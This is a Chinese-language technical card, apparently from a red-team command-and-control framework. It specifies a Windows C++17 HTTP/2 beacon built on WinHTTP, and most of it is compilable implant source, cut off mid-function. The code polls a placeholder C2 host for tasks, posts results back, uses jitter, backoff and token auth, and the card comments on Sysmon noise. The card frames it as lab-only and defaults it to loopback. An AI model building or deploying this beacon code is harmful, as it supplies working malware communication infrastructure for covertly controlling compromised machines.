# HTTP/2 beacon（R-C2X-53）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64（HTTP/2 需 Windows 10 1803 起，低版本 `WinHttpSetOption` 返回 `ERROR_WINHTTP_INVALID_OPTION` 即视为不支持并回退 HTTP/1.1） ｜ 依赖与版本：MSVC 19.3x（VS 2022 17.x 工具集）`cl`、Windows SDK 10.0.22621（`winhttp.h`、`winhttp.lib`）、系统自带 `winhttp.dll`（WinHTTP 5.1 同步 API） ｜ 前提与权限：仅已授权隔离靶场或自有本地 HTTP/2 服务；服务端 ALPN 协商 `h2`（自建 nginx 或 Go http2）或提供明文 prior-knowledge h2c 监听；HTTPS 模式下服务端证书须被本机系统信任库信任；普通用户权限即可，不写注册表、不安装服务 ｜ 动作：单个 WinHTTP 会话内复用连接，按 `WinHttpOpen → WinHttpConnect → WinHttpOpenRequest(..., WINHTTP_FLAG_SECURE) → WinHttpSetOption(WINHTTP_OPTION_ENABLE_HTTP_PROTOCOL, WINHTTP_PROTOCOL_FLAG_HTTP2) → WinHttpSendRequest → WinHttpReceiveResponse → WinHttpQueryHeaders(WINHTTP_QUERY_VERSION)` 核对 `HTTP/2.0`、降级告警、`WinHttpReadData` 循环读体、`WinHttpQueryHeaders(WINHTTP_QUERY_STATUS_CODE)` 判 200/204/404，随后 `POST <URI_RESULT>` 回传结果并按间隔退避轮询 ｜ 占位符：`<C2_HOST>`、`<C2_PORT>`、`<URI_POLL>`、`<URI_RESULT>`、`<BEACON_INTERVAL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应清单行 R-C2X-53，给出用 WinHTTP 启用 HTTP/2 的 beacon 客户端单文件骨架，与 [协议与帧格式约定](../协议与帧格式约定.md)（D03）和 [server/API契约](../server/API契约.md)（D04）的 `/poll`、`/result` 信封与状态码口径对齐，调用链结构参照 [HTTP beacon 轮询（WinHTTP）](../beacon/HTTP轮询WinHTTP.md)（R-C2X-01），但只聚焦协议版本协商与降级核对。

- 只连接自建本地或隔离靶场的 HTTP/2 TLS 服务（ALPN=`h2`）或明文 prior-knowledge h2c 服务；源码不含真实 C2 地址、域名、令牌或密钥，编译期默认宏只指向回环 `127.0.0.1` 与靶场端口。
- 本卡不实现 `/register`、不执行命令、不创建进程。按 D04 第 4 节，`/poll` 的 `beacon` 信封要求 `sid` 为已注册会话，因此运行前需由 R-C2X-01 的注册流程或 D02 的 `CSKF_SESSION_ID`（默认 `a1b2c3d4e5f60718`，虚构靶场值）提供与服务端一致的会话 ID。
- 单个 `WinHttpOpen` 会话与单个 `WinHttpConnect` 连接句柄在进程生命周期内复用；每轮请求新建并关闭一个 `hRequest`。本卡只做单流轮询，HTTP/2 多路复用仅留 `StreamScheduler` 接口，不在本卡并发提交。
- 不做强制 h2：任何不支持 HTTP/2 的情况都记录 `WARN` 降级告警并继续以 HTTP/1.1 完成业务；若需“只允许 h2”，可在 `WinHttpOpenRequest` 后设置 `WINHTTP_OPTION_HTTP_PROTOCOL_REQUIRED = TRUE`（Windows 10 1903 起，默认 FALSE），此时降级会直接使请求失败，按退出码 3 `E_VERSION` 处理。

## 调用链关键约定与易错点

1. **选项句柄与常量**：`WINHTTP_OPTION_ENABLE_HTTP_PROTOCOL` 是 `DWORD` 位掩码，可在会话句柄或请求句柄上设置；本卡在 `WinHttpOpenRequest` 之后、`WinHttpSendRequest` 之前对 `hRequest` 调用 `WinHttpSetOption(hRequest, WINHTTP_OPTION_ENABLE_HTTP_PROTOCOL, &proto, sizeof(proto))`，其中 `DWORD proto = WINHTTP_PROTOCOL_FLAG_HTTP2`（`0x1`）；`0x0` 只允许 HTTP/1.1 及更早版本，且该选项**不能禁用** HTTP/1.1，默认值为 `0x0`（Microsoft Learn「Option flags」已核对）。Microsoft Learn 的选项表把该选项的最早客户端列为 Windows 10 1607，而本卡按清单行要求以 Windows 10 1803 作为 HTTP/2 beacon 的最低可用版本；旧版 Windows 或不支持该选项的 WinHTTP 栈返回 `FALSE` 且 `GetLastError() == ERROR_WINHTTP_INVALID_OPTION`（12018），这是明确的系统级“不支持”信号，本卡据此置 `proto = 0`、写 `protocol.unsupported` 告警并回退 HTTP/1.1，不按致命错误处理。
2. **TLS ALPN 与 h2c prior-knowledge 的差别**：默认 `h2` 模式设置 `WINHTTP_FLAG_SECURE`，TLS 握手阶段由 Schannel 通过 ALPN 协商 `h2`（服务端需同时声明 `h2`；若只声明 `http/1.1`，连接在握手成功后以 HTTP/1.1 继续）。`h2c` 模式（`--mode h2c`）不设 `WINHTTP_FLAG_SECURE`，也不发 TLS ClientHello，不存在 ALPN；客户端需对服务端直接发送 HTTP/2 连接前导与 SETTINGS 帧（prior-knowledge），要求服务端支持明文 h2c。若服务端只支持 HTTP/1.1，WinHTTP 可能静默回落 HTTP/1.1，因此**不能假定设置选项即协商成功**，必须用响应版本头核对。WinHTTP 在各系统版本对明文 h2c prior-knowledge 的支持范围需在隔离靶场实测确认，写卡时未在运行环境验证。
3. **版本核对以 `WINHTTP_QUERY_VERSION` 为准**：`WinHttpReceiveResponse` 完成后调用 `WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_VERSION, WINHTTP_HEADER_NAME_BY_INDEX, ...)`，先以 `WINHTTP_NO_OUTPUT_BUFFER` 取长度（`ERROR_INSUFFICIENT_BUFFER`），再分配宽字符缓冲重查。HTTP/2 响应状态行在 WinHTTP 中通常呈 `HTTP/2.0`，HTTP/1.1 为 `HTTP/1.1`；只要不是 `HTTP/2.0`（或 `HTTP/2`），即写 `protocol.downgrade` 告警并把该次响应标记为降级。`WINHTTP_OPTION_HTTP_PROTOCOL_USED`（Windows 10 1607 起，请求句柄可查询）返回 `DWORD` 位掩码，只作辅助证据；版本头缺失（`ERROR_WINHTTP_HEADER_NOT_FOUND`）同样视为降级，不终止流程。
4. **会话级连接复用与单流边界**：`WinHttpOpen` 创建会话、`WinHttpConnect` 创建连接对象，但真实 TCP/TLS 连接由首个 `WinHttpSendRequest` 触发；同一 `hConnect` 上连续 `WinHttpOpenRequest` 会复用已有 HTTP/2 连接与已协商的流（HTTP/1.1 复用 keep-alive 连接）。不要每次轮询都重新 `WinHttpOpen` / `WinHttpConnect`，否则会丢失连接复用并放大 TLS 握手与 Sysmon 3 事件。`WINHTTP_OPTION_DISABLE_FEATURE` 的 `WINHTTP_DISABLE_KEEP_ALIVE` 不可设置。代码中的 `StreamScheduler` 预留 `enqueue`/`submit` 接口，目前顺序提交单条请求，后续可替换为 WinHTTP 异步回调或多流并发而不改动会话与配置层。
5. **超时与状态码判读**：用 `WinHttpSetTimeouts(hSession, 5000, 5000, 10000, 15000)` 分别限定解析、建连、发送、接收毫秒数；`ERROR_WINHTTP_TIMEOUT` 归 `E_TIMEOUT`（退出码 2）。`WinHttpQueryHeaders(WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, ...)` 返回 `DWORD` 状态码：`200` 表示有任务或回执（需 `WinHttpReadData` 读体并按 D03 解析信封），`204` 表示 `/poll` 无任务且无响应体（不读体，正常 `rc=0`），`404` 按 D02/D03 归 `E_NOT_FOUND`（`rc=1`，退避后重试，连续 5 次退出 1）。`401` 归 `E_AUTH`（`rc=4`）、`413` 归 `E_FRAME`（`rc=3`）、`429` 归 `E_RATE_LIMIT`（`rc=2`）、`503` 归 `E_INTERNAL`（`rc=2`）；响应体中的 `error` 信封短码优先于状态码兜底。
6. **与 D03/D04 信封的对应**：`/poll` 与 `/result` 均为 `POST`，请求体直接是一条 D03 信封 JSON（封装 A，不加长度前缀），媒体类型固定 `Content-Type: application/json;charset=utf-8`，并带 `Authorization: Bearer <AUTH_TOKEN>`。`beacon` 信封 `type="beacon"`、`sid` 非空、`tid=""`、`seq=0`、`total=1`、`enc="json"`、`data={"status":"idle",...}`；`200` 响应的 `task` 信封本卡只接受 `seq=0`、`total=1`、`enc="json"`（多分片按 `E_FRAG` 退出 3，留待 R-C2X-52/131）；`result` 信封 `rc=0`、`err="E_OK"`、`data` 为结构化短结果，服务端回执 `202`/`200` + `ack` 信封。清单行的 `<URI_POLL>`、`<URI_RESULT>` 对应 D04 的 `<URI>/poll`、`<URI>/result`（默认 `<URI>` = `/api/v1`）。

## 配置占位符与日志表

按 D02 第 3 节，四层注入优先级为 `命令行 > CSKF_<NAME> 环境变量 > JSON 配置文件字段 <name> > 编译期默认宏 CSKF_<NAME>_DEFAULT`。配置文件路径按 `--config` > `CSKF_CONFIG` > `./cskf.json` 解析；显式指定但不存在退出 1（`E_ARG`），默认路径不存在时跳过文件层。`<AUTH_TOKEN>` 按 D04 第 1.4 节为必填预共享令牌，只从 `CSKF_AUTH_TOKEN` 或未入库的本地配置 `auth_token` 读取，不接受命令行参数、无编译期宏，禁止入源码与日志；`--selftest` 不建连，故不要求令牌。

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 本卡命令行 |
| --- | --- | --- | --- | --- | --- |
| `<C2_HOST>` | host，默认 `127.0.0.1` | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT` | `--c2-host` |
| `<C2_PORT>` | uint16，默认 `8443` | `c2_port` | `CSKF_C2_PORT` | `CSKF_C2_PORT_DEFAULT` | `--c2-port` |
| `<URI_POLL>` | string，默认 `/api/v1/poll`（`<URI>/poll`） | `uri_poll` | `CSKF_URI_POLL` | `CSKF_URI_POLL_DEFAULT` | `--uri-poll` |
| `<URI_RESULT>` | string，默认 `/api/v1/result`（`<URI>/result`） | `uri_result` | `CSKF_URI_RESULT` | `CSKF_URI_RESULT_DEFAULT` | `--uri-result` |
| `<BEACON_INTERVAL>` | uint32 秒，默认 `60`（1–86400） | `beacon_interval` | `CSKF_BEACON_INTERVAL` | `CSKF_BEACON_INTERVAL_DEFAULT` | `--beacon-interval` |
| （D02 共用补充）`<AUTH_TOKEN>` | secret，无默认（16–256 字符） | `auth_token` | `CSKF_AUTH_TOKEN` | 禁止 | 禁止 |
| （D02 共用补充）`<SESSION_ID>` | string，默认 `a1b2c3d4e5f60718` | `session_id` | `CSKF_SESSION_ID` | `CSKF_SESSION_ID_DEFAULT` | 无 |
| （本卡自定义）协议模式 | enum，`h2` 或 `h2c`，默认 `h2` | `mode` | `CSKF_MODE` | `CSKF_MODE_DEFAULT` | `--mode` |
| （本卡自定义）自检轮数 | int，默认 `0`（持续轮询） | `max_polls` | `CSKF_MAX_POLLS` | `CSKF_MAX_POLLS_DEFAULT` | `--max-polls` |

配置文件示例（`auth_token` 留空，仅隔离靶场值；`mode=h2c` 时服务端须提供明文 prior-knowledge 监听）：

```json
{
  "c2_host": "127.0.0.1",
  "c2_port": 8443,
  "uri_poll": "/api/v1/poll",
  "uri_result": "/api/v1/result",
  "beacon_interval": 60,
  "session_id": "a1b2c3d4e5f60718",
  "mode": "h2",
  "auth_token": ""
}
```
条件：仅用于已授权隔离靶场；含真实令牌的配置文件不得入库，`auth_token` 留空时用 `CSKF_AUTH_TOKEN` 注入（16–256 字符，字符集 `[A-Za-z0-9._~-]`）。
检测/噪声：配置文件本身不是网络检测对象；Sysmon 11（FileCreate）只在创建或写入时留记录，运行日志与配置不要放进版本库。

`stderr` 日志为 JSON Lines（UTF-8 无 BOM，每行一个完整对象，≤4 KiB），固定字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`（`DEBUG`/`INFO`/`WARN`/`ERROR`）、`component`（固定 `beacon`）、`event`、`session_id`、`task_id`、`rc`（0–4）、`msg`（≤256 字符）；可选字段 `err`、`remote_addr`（`<C2_HOST>:<C2_PORT>`）、`bytes`、`duration_ms`，不适用时省略。不新增 D02 之外的字段；协议版本写入 `msg` 或 `err` 文本。令牌、`Authorization` 头与完整载荷不写日志；`remote_addr` 记录主机名而非反解 IP，需与主机侧 DNS 日志关联时才可换算为 IP:端口。

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"beacon","event":"config.loaded","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"config loaded: auth_token=*** mode=h2"}
{"ts":"2026-12-22T08:00:00.180Z","level":"INFO","component":"beacon","event":"protocol.selected","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"poll: WINHTTP_OPTION_ENABLE_HTTP_PROTOCOL=0x1 flag=WINHTTP_FLAG_SECURE","remote_addr":"127.0.0.1:8443"}
{"ts":"2026-12-22T08:00:00.210Z","level":"WARN","component":"beacon","event":"protocol.downgrade","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"negotiated HTTP/1.1, expected HTTP/2.0","err":"E_VERSION: version header HTTP/1.1, expected HTTP/2.0","remote_addr":"127.0.0.1:8443"}
{"ts":"2026-12-22T08:00:00.212Z","level":"INFO","component":"beacon","event":"poll.empty","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"no task pending","remote_addr":"127.0.0.1:8443","bytes":0,"duration_ms":3}
```
条件：日志输出到 `stderr`，分析时重定向到仅当前用户可读写的受控文件，用完删除；每条可用 `jq -c .` 校验。
检测/噪声：日志为本机自产记录，不是系统遥测；降级告警以 `event=protocol.downgrade` 或 `protocol.unsupported`、`level=WARN` 过滤，`err` 只含短码与原因，不含令牌与载荷。

退出码按 D02 第 5.1 节：`0` 成功（`--max-polls N` 达到或 Ctrl+C 正常停止）、`1` 参数/配置错误（`E_ARG`、`E_NOT_FOUND`）、`2` 网络与远端错误（`E_NET`、`E_TIMEOUT`、`E_RATE_LIMIT`、`E_INTERNAL`）、`3` 校验/解析/帧错误（`E_VERIFY`、`E_FRAME`、`E_JSON`、`E_VERSION`、`E_TYPE`、`E_FRAG`）、`4` 权限/鉴权失败（`E_AUTH`、`E_PERM`）。降级告警本身不改变退出码，仍按本次 HTTP 请求结果返回。

## 代码单元：完整可编译源码

下面一个代码块是完整自包含的单文件 C++17 源码，保存为 `HTTP2_WinHTTP.cpp`（UTF-8 无 BOM），不依赖自定义头文件或第三方库，包含配置四层合并、`--selftest`、WinHTTP 调用链、版本核对与降级告警、读体循环、状态码判读、`POST <URI_RESULT>` 回传、退避与句柄清理，关键选项常量与失败条件均在注释中说明。

```cpp
// HTTP2_WinHTTP.cpp — R-C2X-53 HTTP/2 beacon（C++17 / MSVC x64）
// 调用链：WinHttpOpen -> WinHttpSetTimeouts -> WinHttpConnect -> WinHttpOpenRequest
//        -> WinHttpSetOption(WINHTTP_OPTION_ENABLE_HTTP_PROTOCOL, WINHTTP_PROTOCOL_FLAG_HTTP2)
//        -> WinHttpAddRequestHeaders -> WinHttpSendRequest -> WinHttpReceiveResponse
//        -> WinHttpQueryHeaders(WINHTTP_QUERY_VERSION / STATUS_CODE) -> WinHttpReadData 循环
//        -> 解析 D03 信封 -> POST <URI_RESULT> -> 退避休眠
// 安全边界：仅用于已授权隔离靶场；默认宏只指向回环，不含真实地址、令牌与密钥。
// 配置注入：命令行 > CSKF_* 环境变量 > JSON 配置文件 > 编译期默认宏（D02 第 3 节）。
// 编译：cl /nologo /EHsc /std:c++17 HTTP2_WinHTTP.cpp /link winhttp.lib
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winhttp.h>
#pragma comment(lib, "winhttp.lib")
#include <algorithm>
#include <cerrno>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <exception>
#include <string>
#include <utility>
#include <vector>

#ifndef CSKF_C2_HOST_DEFAULT
#define CSKF_C2_HOST_DEFAULT "127.0.0.1"           // 隔离靶场回环默认值
#endif
#ifndef CSKF_C2_PORT_DEFAULT
#define CSKF_C2_PORT_DEFAULT 8443                  // 靶场非特权端口
#endif
#ifndef CSKF_URI_POLL_DEFAULT
#define CSKF_URI_POLL_DEFAULT "/api/v1/poll"       // D04 第 4 节 <URI>/poll
#endif
#ifndef CSKF_URI_RESULT_DEFAULT
#define CSKF_URI_RESULT_DEFAULT "/api/v1/result"   // D04 第 6 节 <URI>/result
#endif
#ifndef CSKF_BEACON_INTERVAL_DEFAULT
#define CSKF_BEACON_INTERVAL_DEFAULT 60            // 秒，D02 范围 1..86400
#endif
#ifndef CSKF_SESSION_ID_DEFAULT
#define CSKF_SESSION_ID_DEFAULT "a1b2c3d4e5f60718" // D02 虚构靶场会话 ID
#endif
#ifndef CSKF_MODE_DEFAULT
#define CSKF_MODE_DEFAULT "h2"                     // h2=TLS+ALPN；h2c=明文 prior-knowledge
#endif
#ifndef CSKF_MAX_POLLS_DEFAULT
#define CSKF_MAX_POLLS_DEFAULT 0                   // 0 表示持续轮询
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif

namespace {
const wchar_t* kUserAgent = L"CSKF-Lab-H2Beacon/1.0"; // 固定 UA，代理与服务端日志可见
const int kResolveTimeoutMs = 5000, kConnectTimeoutMs = 5000;
const int kSendTimeoutMs = 10000, kReceiveTimeoutMs = 15000; // WinHttpSetTimeouts 四项超时（毫秒）
const int kMaxFailures = 5, kBackoffBaseMs = 2000, kBackoffCapMs = 60000; // 连续失败上限与退避
const int kJitterPercent = 20;                    // BEACON_INTERVAL ±20% 固定抖动
const size_t kMaxConfigBytes = 1024 * 1024;       // D02：配置文件 ≤1 MiB
const size_t kReadChunk = 8192, kMaxBodyBytes = 4194304, kMaxMsgBytes = 256; // D03 4 MiB 硬上限、D02 msg 上限

volatile LONG g_stop = 0;                         // Ctrl+C / Ctrl+Break 停止标志
BOOL WINAPI ctrl_handler(DWORD t) {
    if (t == CTRL_C_EVENT || t == CTRL_BREAK_EVENT || t == CTRL_CLOSE_EVENT) { g_stop = 1; return TRUE; }
    return FALSE;
}
std::string g_session_id = CSKF_SESSION_ID_DEFAULT, g_task_id, g_remote_addr;

// 致命错误：code 为 D02 的 0–4 退出码，err 为 E_* 短码，由 main 统一记日志并返回 code。
struct Fatal { int code; std::string err, msg; };
[[noreturn]] void fatal(int code, const std::string& err, const std::string& msg) {
    throw Fatal{code, err, msg};
}

// ---- 时间、编码与最小 JSON（RFC 8259 严格拒绝 BOM/重复键/NaN）----
uint64_t utc_100ns() {  // FILETIME 100ns 计数，GetSystemTime 取 UTC 日历字段
    FILETIME ft; GetSystemTimeAsFileTime(&ft);
    ULARGE_INTEGER u; u.LowPart = ft.dwLowDateTime; u.HighPart = ft.dwHighDateTime;
    return u.QuadPart;
}
std::string now_utc_ms() {  // RFC 3339 UTC 毫秒时间戳，带 Z（D02 第 4 节）
    SYSTEMTIME st; GetSystemTime(&st);
    char b[40];
    std::snprintf(b, sizeof(b), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
                  st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond,
                  static_cast<unsigned>((utc_100ns() / 10000ULL) % 1000ULL));
    return b;
}
uint64_t unix_ms_now() {  // D03 信封 ts：Unix 毫秒；1601 到 1970 差 116444736000000000×100ns
    uint64_t t = utc_100ns();
    return (t >= 116444736000000000ULL) ? (t - 116444736000000000ULL) / 10000ULL : 0;
}
std::string json_escape(const std::string& s) {  // 控制字符转义，UTF-8 字节透传，不输出换行
    std::string out;
    for (unsigned char c : s) {
        if (c == '"') out += "\\\""; else if (c == '\\') out += "\\\\";
        else if (c == '\n') out += "\\n"; else if (c == '\r') out += "\\r";
        else if (c == '\t') out += "\\t"; else if (c < 0x20) {
            char t[8]; std::snprintf(t, sizeof(t), "\\u%04x", c); out += t;
        } else out += static_cast<char>(c);
    }
    return out;
}
std::string clip(const std::string& s, size_t n) { return s.size() <= n ? s : s.substr(0, n); }
std::wstring utf8_to_utf16(const std::string& s) {
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), -1, nullptr, 0);
    if (n <= 0) return std::wstring();
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), -1, &w[0], n);
    w.resize(static_cast<size_t>(n - 1));
    return w;
}
std::string utf16_to_utf8(const std::wstring& w) {
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), -1, nullptr, 0, nullptr, nullptr);
    if (n <= 0) return std::string();
    std::string s(static_cast<size_t>(n), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), -1, &s[0], n, nullptr, nullptr);
    s.resize(static_cast<size_t>(n - 1));
    return s;
}

struct J {  // 最小 JSON DOM；对象保序，数字区分整数/浮点
    enum T { NUL, BOOL, NUM, STR, ARR, OBJ };
    T t = NUL; bool is_int = false; long long i = 0; double d = 0;
    std::string s; std::vector<J> a; std::vector<std::pair<std::string, J>> o;
    const J* find(const std::string& k) const {
        if (t != OBJ) return nullptr;
        for (const auto& kv : o) if (kv.first == k) return &kv.second;
        return nullptr;
    }
};
class JParser {  // 深度上限 32 防栈耗尽；拒绝重复键、BOM、非法转义、尾随数据
public:
    explicit JParser(const std::string& t) : t_(t), p_(0) {}
    bool parse(J& out, std::string& err) {
        if (t_.size() >= 3 && (unsigned char)t_[0] == 0xEF && (unsigned char)t_[1] == 0xBB &&
            (unsigned char)t_[2] == 0xBF) { err = "E_JSON: UTF-8 BOM forbidden"; return false; }
        ws(); if (!val(out, 0, err)) return false;
        ws(); if (p_ != t_.size()) { err = "E_JSON: trailing data"; return false; }
        return true;
    }
private:
    const std::string& t_; size_t p_;
    void ws() { while (p_ < t_.size() && (t_[p_] == ' ' || t_[p_] == '\t' || t_[p_] == '\n' || t_[p_] == '\r')) ++p_; }
    bool lit(const char* s, size_t n) { if (t_.compare(p_, n, s, n)) return false; p_ += n; return true; }
    bool hex4(uint32_t& cp) {
        if (p_ + 4 > t_.size()) return false;
        cp = 0;
        for (int k = 0; k < 4; ++k) {
            char c = t_[p_++]; cp <<= 4;
            if (c >= '0' && c <= '9') cp |= static_cast<uint32_t>(c - '0');
            else if (c >= 'a' && c <= 'f') cp |= static_cast<uint32_t>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') cp |= static_cast<uint32_t>(c - 'A' + 10);
            else return false;
        }
        return true;
    }
    static void u8(std::string& o, uint32_t cp) {  // Unicode 码点 -> UTF-8
        if (cp <= 0x7F) o += (char)cp;
        else if (cp <= 0x7FF) { o += (char)(0xC0 | (cp >> 6)); o += (char)(0x80 | (cp & 0x3F)); }
        else if (cp <= 0xFFFF) { o += (char)(0xE0 | (cp >> 12)); o += (char)(0x80 | ((cp >> 6) & 0x3F)); o += (char)(0x80 | (cp & 0x3F)); }
        else { o += (char)(0xF0 | (cp >> 18)); o += (char)(0x80 | ((cp >> 12) & 0x3F)); o += (char)(0x80 | ((cp >> 6) & 0x3F)); o += (char)(0x80 | (cp & 0x3F)); }
    }
    bool str(std::string& o) {  // 支持 \uXXXX 与代理项对；拒绝孤立代理项与裸控制字符
        if (p_ >= t_.size() || t_[p_] != '"') return false;
        ++p_; o.clear();
        while (p_ < t_.size()) {
            unsigned char c = (unsigned char)t_[p_++];
            if (c == '"') return true;
            if (c < 0x20) return false;
            if (c != '\\') { o += (char)c; continue; }
            if (p_ >= t_.size()) return false;
            char e = t_[p_++];
            if (e == '"' || e == '\\' || e == '/') o += e;
            else if (e == 'b') o += '\b'; else if (e == 'f') o += '\f';
            else if (e == 'n') o += '\n'; else if (e == 'r') o += '\r'; else if (e == 't') o += '\t';
            else if (e == 'u') {
                uint32_t cp = 0; if (!hex4(cp)) return false;
                if (cp >= 0xD800 && cp <= 0xDBFF) {
                    if (p_ + 2 > t_.size() || t_[p_] != '\\' || t_[p_ + 1] != 'u') return false;
                    p_ += 2; uint32_t lo = 0;
                    if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                    cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;
                u8(o, cp);
            } else return false;
        }
        return false;
    }
    bool val(J& j, int depth, std::string& err) {
        if (depth > 32) { err = "E_JSON: nesting too deep"; return false; }
        ws(); if (p_ >= t_.size()) { err = "E_JSON: unexpected end"; return false; }
        char c = t_[p_];
        if (c == '"') { j = J(); j.t = J::STR; if (!str(j.s)) { err = "E_JSON: bad string"; return false; } return true; }
        if (c == '{') {
            ++p_; j = J(); j.t = J::OBJ; ws();
            if (p_ < t_.size() && t_[p_] == '}') { ++p_; return true; }
            while (true) {
                ws(); std::string k;
                if (!str(k)) { err = "E_JSON: bad object key"; return false; }
                for (const auto& kv : j.o) if (kv.first == k) { err = "E_JSON: duplicate key"; return false; }
                ws(); if (p_ >= t_.size() || t_[p_] != ':') { err = "E_JSON: missing colon"; return false; }
                ++p_; J child;
                if (!val(child, depth + 1, err)) return false;
                j.o.emplace_back(std::move(k), std::move(child));
                ws(); if (p_ >= t_.size()) { err = "E_JSON: unterminated object"; return false; }
                if (t_[p_] == '}') { ++p_; return true; }
                if (t_[p_] != ',') { err = "E_JSON: missing comma"; return false; }
                ++p_;
            }
        }
        if (c == '[') {
            ++p_; j = J(); j.t = J::ARR; ws();
            if (p_ < t_.size() && t_[p_] == ']') { ++p_; return true; }
            while (true) {
                J child; if (!val(child, depth + 1, err)) return false;
                j.a.push_back(std::move(child)); ws();
                if (p_ >= t_.size()) { err = "E_JSON: unterminated array"; return false; }
                if (t_[p_] == ']') { ++p_; return true; }
                if (t_[p_] != ',') { err = "E_JSON: missing comma"; return false; }
                ++p_;
            }
        }
        if (c == 't') { if (!lit("true", 4)) { err = "E_JSON: bad literal"; return false; } j = J(); j.t = J::BOOL; return true; }
        if (c == 'f') { if (!lit("false", 5)) { err = "E_JSON: bad literal"; return false; } j = J(); j.t = J::BOOL; return true; }
        if (c == 'n') { if (!lit("null", 4)) { err = "E_JSON: bad literal"; return false; } j = J(); return true; }
        if (c == '-' || (c >= '0' && c <= '9')) {
            size_t st = p_; if (t_[p_] == '-') ++p_;
            if (p_ >= t_.size() || t_[p_] < '0' || t_[p_] > '9') { err = "E_JSON: bad number"; return false; }
            if (t_[p_] == '0') ++p_; else while (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') ++p_;
            bool is_int = true;
            if (p_ < t_.size() && t_[p_] == '.') {
                is_int = false; ++p_;
                if (p_ >= t_.size() || t_[p_] < '0' || t_[p_] > '9') { err = "E_JSON: bad fraction"; return false; }
                while (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') ++p_;
            }
            if (p_ < t_.size() && (t_[p_] == 'e' || t_[p_] == 'E')) {
                is_int = false; ++p_;
                if (p_ < t_.size() && (t_[p_] == '+' || t_[p_] == '-')) ++p_;
                if (p_ >= t_.size() || t_[p_] < '0' || t_[p_] > '9') { err = "E_JSON: bad exponent"; return false; }
                while (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') ++p_;
            }
            std::string n = t_.substr(st, p_ - st);
            j = J(); j.t = J::NUM; j.is_int = is_int; j.d = std::strtod(n.c_str(), nullptr);
            if (is_int) j.i = std::strtoll(n.c_str(), nullptr, 10);
            return true;
        }
        err = "E_JSON: unexpected token"; return false;
    }
};

// ---- D02 退出码分类与 JSON Lines 日志 ----
int rc_for_err(const std::string& e) {
    if (e == "E_OK") return 0;
    if (e == "E_ARG" || e == "E_NOT_FOUND") return 1;
    if (e == "E_NET" || e == "E_TIMEOUT" || e == "E_RATE_LIMIT" || e == "E_INTERNAL") return 2;
    if (e == "E_VERIFY" || e == "E_FRAME" || e == "E_JSON" || e == "E_VERSION" || e == "E_TYPE" || e == "E_FRAG") return 3;
    if (e == "E_PERM" || e == "E_AUTH") return 4;
    return 3;
}
std::string err_from_status(int s) {  // 仅当响应体不是合法 error 信封时兜底
    switch (s) {
        case 400: return "E_ARG"; case 401: return "E_AUTH"; case 404: return "E_NOT_FOUND";
        case 409: return "E_FRAG"; case 413: return "E_FRAME"; case 429: return "E_RATE_LIMIT";
        case 503: return "E_INTERNAL"; default: return s >= 500 ? "E_INTERNAL" : "E_JSON";
    }
}
const char* winhttp_err_code(DWORD e) {  // ERROR_WINHTTP_INVALID_OPTION 由选项层单独处理为降级
    if (e == ERROR_WINHTTP_TIMEOUT) return "E_TIMEOUT";
    if (e == ERROR_WINHTTP_SECURE_FAILURE) return "E_VERIFY";
    return "E_NET";
}
void log_line(const char* level, const char* event, int rc, const std::string& msg,
              const std::string& err = "", int bytes = -1, int duration_ms = -1) {
    std::string l = "{\"ts\":\"" + now_utc_ms() + "\",\"level\":\"" + level +
        "\",\"component\":\"beacon\",\"event\":\"" + event +
        "\",\"session_id\":\"" + json_escape(g_session_id) +
        "\",\"task_id\":\"" + json_escape(g_task_id) +
        "\",\"rc\":" + std::to_string(rc) + ",\"msg\":\"" + json_escape(clip(msg, kMaxMsgBytes)) + "\"";
    if (!err.empty()) l += ",\"err\":\"" + json_escape(clip(err, kMaxMsgBytes)) + "\"";
    if (!g_remote_addr.empty()) l += ",\"remote_addr\":\"" + json_escape(g_remote_addr) + "\"";
    if (bytes >= 0) l += ",\"bytes\":" + std::to_string(bytes);
    if (duration_ms >= 0) l += ",\"duration_ms\":" + std::to_string(duration_ms);
    l += "}\n";
    std::fwrite(l.data(), 1, l.size(), stderr);
    std::fflush(stderr);
}

// ---- 配置四层合并（D02 第 3 节）----
struct Config {
    std::string host = CSKF_C2_HOST_DEFAULT, uri_poll = CSKF_URI_POLL_DEFAULT,
                uri_result = CSKF_URI_RESULT_DEFAULT, auth_token, session_id = CSKF_SESSION_ID_DEFAULT,
                mode = CSKF_MODE_DEFAULT, config_path = CSKF_CONFIG_DEFAULT;
    uint16_t port = CSKF_C2_PORT_DEFAULT;
    uint32_t interval = CSKF_BEACON_INTERVAL_DEFAULT;
    int max_polls = CSKF_MAX_POLLS_DEFAULT;
    bool selftest = false, secure = true;
};
bool parse_u64(const std::string& s, uint64_t& v) {
